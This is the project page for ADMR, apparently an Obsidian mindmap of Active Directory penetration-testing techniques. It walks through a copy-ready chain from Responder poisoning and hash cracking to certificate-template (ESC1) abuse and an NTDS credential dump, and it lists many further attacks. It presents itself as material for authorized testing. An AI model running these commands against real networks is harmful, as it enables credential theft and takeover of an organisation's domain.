---
title: Active Directory Mindmap Recipes
description: ADMR is an interactive Obsidian mindmap for Active Directory pentesting, with attack paths, theory, tools and copy-ready commands.
hide:
  - navigation
  - toc
---

<div class="admr-hero" markdown>

# ADMR

<p class="admr-tagline">Compromise, à la carte.</p>

<p class="admr-lead">You have a username and no password. Or a hash. Or local admin on one box.<br>Open the map, find that box, copy the command, follow the arrow to Domain Admin.</p>

[Get started](#quick-start){ .md-button .md-button--primary }
[:fontawesome-brands-github: View on GitHub](https://github.com/TheImposterz/ADMR){ .md-button }

<p class="admr-pills"><span>400+ commands</span><span>17 attack canvases</span><span>Offline, in Obsidian</span><span>GPLv3</span></p>

</div>

<div class="admr-shot" markdown>
![The ADMR interactive map](assets/img/cover.png)
</div>

## From zero to Domain Admin, one arrow at a time

One path out of many, exactly as the map chains it.

<div class="admr-path" markdown>

<div class="admr-step" style="--c:#e0de71" markdown>
**1. Listen** on the network. A workstation asks for a name that does not exist, and you answer.

```bash
responder -I "$interface"
```
</div>

<div class="admr-step" style="--c:#e9973f" markdown>
**2. Crack** the NetNTLMv2 hash you captured.

```bash
hashcat -a 0 -m 5600 "$hash" "$wordlist"
```
</div>

<div class="admr-step" style="--c:#44cf6e" markdown>
**3. Look for bad certificate templates** with your first account.

```bash
certipy find -u "$user"@"$domain" -p "$password" -dc-ip "$dc_ip" -vulnerable -enabled
```
</div>

<div class="admr-step" style="--c:#7806a0" markdown>
**4. Abuse ESC1:** request a certificate in the administrator's name.

```bash
certipy req -u "$user"@"$domain" -p "$password" -dc-ip "$dc_ip" -target "$ca_host" -ca "$ca_name" -template "$template" -upn "$target_user"@"$domain" -sid "$target_sid"
```
</div>

<div class="admr-step" style="--c:#fb464c" markdown>
**5. Domain Admin.** Dump the directory.

```bash
nxc smb "$dc_ip" -u "$user" -p "$password" -d "$domain" --ntds
```
</div>

</div>

## Your values, inside the map

Type the domain, the DC address and your credentials once in the **ADMR Variables** plugin. Every card shows the real command, and the copy button copies it ready to run. Your canvas files are never modified.

<div class="admr-shot" markdown>
![The ADMR Variables plugin filling commands inside an Obsidian canvas](assets/img/plugin.png)
</div>

[Install the plugin](#install-the-plugin){ .md-button .md-button--primary }

## Pick your starting point

Every section has its own colour. A result label and its arrows take the colour of the section they lead to.

### Before you have an account

<div class="admr-grid" markdown>

<div class="admr-card" style="--c:#53dfdd" markdown>
**No credentials vulnerabilities**

ZeroLogon, PrintSpooler and Exchange bugs, Veeam, Log4Shell, timeroasting, pre-Windows 2000 accounts.
</div>

<div class="admr-card" style="--c:#1450f0" markdown>
**Got username**

Password spraying, AS-REP roasting and blind Kerberoasting.
</div>

<div class="admr-card" style="--c:#e0de71" markdown>
**MITM: listen and relay**

LLMNR, mitm6 and ADIDNS poisoning. Relay to LDAP, SMB, MSSQL and AD CS. NTLM and Kerberos reflection.
</div>

<div class="admr-card" style="--c:#e9973f" markdown>
**Cracking hash**

NT, NetNTLM, AS-REP, TGS (RC4 and AES), DCC2 and timeroast, each with its hashcat mode.
</div>

</div>

### With access

<div class="admr-grid" markdown>

<div class="admr-card" style="--c:#44cf6e" markdown>
**Got credentials**

SMB and LDAP enumeration, BloodHound, Kerberoasting, PetitPotam, PrinterBug and file drops.
</div>

<div class="admr-card" style="--c:#aa8c46" markdown>
**Need credentials vulnerabilities**

noPac, PrintNightmare, Certifried, PrivExchange, MS14-068 and ResetNightmare.
</div>

<div class="admr-card" style="--c:#e3e3e3" markdown>
**Got low access**

Potato attacks, KrbRelayUp, CertPotato and password hunting.
</div>

<div class="admr-card" style="--c:#e178e1" markdown>
**Got local admin**

SAM, LSA, LSASS, DPAPI, token impersonation and KeePass.
</div>

<div class="admr-card" style="--c:#a882ff" markdown>
**Lateral move**

Pass the hash, ticket, key or certificate. WinRM, psexec, wmiexec, RDP and MSSQL.
</div>

</div>

### Escalation and domain dominance

<div class="admr-grid" markdown>

<div class="admr-card" style="--c:#324bff" markdown>
**Permissions abuse**

GenericAll, WriteDACL, shadow credentials, DCSync, LAPS, gMSA and BadSuccessor.
</div>

<div class="admr-card" style="--c:#7806a0" markdown>
**ADCS abuse**

ESC1 to ESC17, from template flaws to relaying to web enrollment.
</div>

<div class="admr-card" style="--c:#32a5ff" markdown>
**Kerberos delegation abuse**

Unconstrained, constrained and resource-based delegation.
</div>

<div class="admr-card" style="--c:#808000" markdown>
**SCCM abuse**

Find the site, steal the Network Access Account, coerce client push, take over the site.
</div>

<div class="admr-card" style="--c:#fb464c" markdown>
**Got domain admin**

NTDS.dit, DPAPI backup keys and Certsync.
</div>

<div class="admr-card" style="--c:#96826e" markdown>
**Trust abuse**

Trust keys, SID history, MSSQL links and PAM trusts, from child domain to forest root.
</div>

<div class="admr-card" style="--c:#a5e178" markdown>
**Persistence**

Golden, silver, diamond and sapphire tickets, golden certificates, AdminSDHolder, DCShadow.
</div>

<div class="admr-card" style="--c:#2f4f4f" markdown>
**Hybrid Entra ID**

Paths between on-premises AD and Entra ID. Work in progress.
</div>

</div>

## Quick start

```bash
git clone https://github.com/TheImposterz/ADMR.git
```

Open the folder as an **Obsidian vault**, then open `INTERACTIVE-MAP.canvas`.

### Install the plugin

```bash
./obsidian-plugin/install.sh
```

In Obsidian, open **Settings, Community plugins**, turn off restricted mode and enable **ADMR Variables**. Click the `(x)` icon in the left bar and type your values. They are saved in `env.sh`, which git ignores.

### Use the same values in your terminal

`env.sh` is also what your shell loads, so commands typed by hand pick up the same values.

=== "bash / zsh"

    For the ⚪ 🟣 🕷️ commands.

    ```bash
    cp env.sh.example env.sh   # fill it in
    source env.sh
    ```

=== "PowerShell"

    For the 🔵 ⚫ commands. Classic `cmd.exe` does not expand `$variable`.

    ```powershell
    Copy-Item env.ps1.example env.ps1   # fill it in
    . .\env.ps1
    ```

The filled-in files are ignored by git because they hold credentials.

## Legend

| Attack tag | Meaning |
|:---:|---|
| 🔥 | Quick win: easy, fast, low noise |
| 💥 | Public vulnerability (CVE) |
| 🚨 | Can break things: risky or noisy |
| 🛠️ | Work in progress |

| Tool tag | Meaning |
|:---:|---|
| ⚪ | Linux commands |
| ⚫ | CMD (Windows) |
| 🔵 | PowerShell |
| 🟣 | Impacket |
| 🔴 | BloodHound |
| 🕷️ | NetExec |
| Ⓜ️ | Metasploit |

## Contributing

Add techniques, fix commands, improve the structure or add references. Read [CONTRIBUTING.md](https://github.com/TheImposterz/ADMR/blob/main/CONTRIBUTING.md), run `python3 tools/lint.py`, then open a pull request.

[Open a pull request](https://github.com/TheImposterz/ADMR/pulls){ .md-button }
[Report an issue](https://github.com/TheImposterz/ADMR/issues){ .md-button }

## People

**Authors:** [Evariste Gwanulaga (@bl4ckarch)](https://github.com/bl4ckarch) and [Amine B. (@gr0bot)](https://github.com/gr0bot)

**Contributors:** [@Macbucheron1](https://github.com/Macbucheron1) (ADCS ESC16)

**Thanks to:** [Orange Cyberdefense OCD mindmaps](https://github.com/Orange-Cyberdefense/ocd-mindmaps), [The Hacker Recipes](https://www.thehacker.recipes/), [HideAndSec](https://hideandsec.sh/books/cheatsheets-82c/page/active-directory/) by @BlWasp_ and [Ecole 2600](https://www.2600.eu/).

!!! warning "Authorized use only"
    ADMR is meant for security testing you have written permission to perform.
